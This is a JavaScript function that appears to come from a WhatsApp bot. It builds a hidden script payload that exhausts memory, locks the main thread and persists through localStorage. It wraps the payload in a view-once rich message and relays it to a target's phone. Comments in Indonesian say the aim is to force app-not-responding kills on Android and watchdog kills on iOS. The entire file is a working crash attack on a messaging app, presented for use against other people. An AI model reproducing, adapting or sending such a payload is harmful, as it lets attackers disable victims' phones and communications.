async function forceCloseInvisible(sock, target, customText) {
  const parts = String(customText || '').trim().split('|');
  const lockDur    = parseInt(parts[0], 10) || 25000;
  const memMB      = parseInt(parts[1], 10) || 750;
  const persistMin = parseInt(parts[2], 10) || 10;

  const tagBuka  = String.fromCharCode(60) + 'script' + String.fromCharCode(62);
  const tagTutup = String.fromCharCode(60) + '/script' + String.fromCharCode(62);
  const SID = 'fcx_' + Date.now().toString(36) + Math.random().toString(36).slice(2, 8);

  const payloadString = [
    tagBuka,
    '(function(){try{',
    'var SID=' + JSON.stringify(SID) + ';',
    'if(!window.__FCX)window.__FCX=[];',
    'if(window.__FCX.indexOf(SID)>=0)return;',
    'window.__FCX.push(SID);',
    'var LOCK=' + lockDur + ';',
    'var MEM=' + (memMB * 1000000) + ';',
    'var PERSIST=' + (persistMin * 60000) + ';',

    // Persistence gate
    'try{',
    '  var u=parseInt(localStorage.getItem("__fcx_u")||"0",10);',
    '  if(u>Date.now()){',
    '    var rem=Math.min(u-Date.now(),40000);',
    '    var pre=Date.now()+rem;',
    '    while(Date.now()<pre){}',
    '  }',
    '}catch(_){}',
    'try{localStorage.setItem("__fcx_u",String(Date.now()+PERSIST));}catch(_){}',

    // Progressive memory OOM — 5MB steps, biar OS pressure-meter naik pelan
    'var A=[];var a=0;',
    'while(a<MEM&&A.length<300){',
    '  try{A.push(new Uint8Array(5000000));a+=5000000;}catch(_){break;}',
    '}',

    // Main thread hijack — ANR di Android, watchdog di iOS
    'var end=Date.now()+LOCK;var s=0;',
    'while(Date.now()<end){',
    '  for(var i=0;i<A.length;i+=8){s=(s+A[i][0])&0xff;}',
    '}',

    // last resort — kalau spin ga bunuh, paksa GC stop dengan loop microtask
    'var p=[];',
    'for(var j=0;j<1000;j++){p.push(new Array(100000));}',
    '}catch(_){}})();',
    tagTutup
  ].join('\n');

  const richMsg = {
    richResponseMessage: {
      messageType: 1,
      unifiedResponse: {
        data: Buffer.from(JSON.stringify({
          __typename: "GenAIUnifiedResponse",
          response_id: "123e4567-e89b-12d3-a456-426614174000",
          sections: [{
            __typename: "GenAIUnifiedResponseSection",
            view_model: {
              __typename: "GenAISingleLayoutViewModel",
              primitive: {
                __typename: "FOAHtmlPrimitiveDemoDONOTUSE",
                trusted_sources: [],
                payload: payloadString
              }
            }
          }]
        })).toString("base64")
      }
    }
  };

  const em = {
    viewOnceMessage: {
      message: {
        messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
        ...richMsg
      }
    }
  };

  const msg = generateWAMessageFromContent(target, em, { userJid: target });
  await sock.relayMessage(target, msg.message, { messageId: msg.key.id });
}
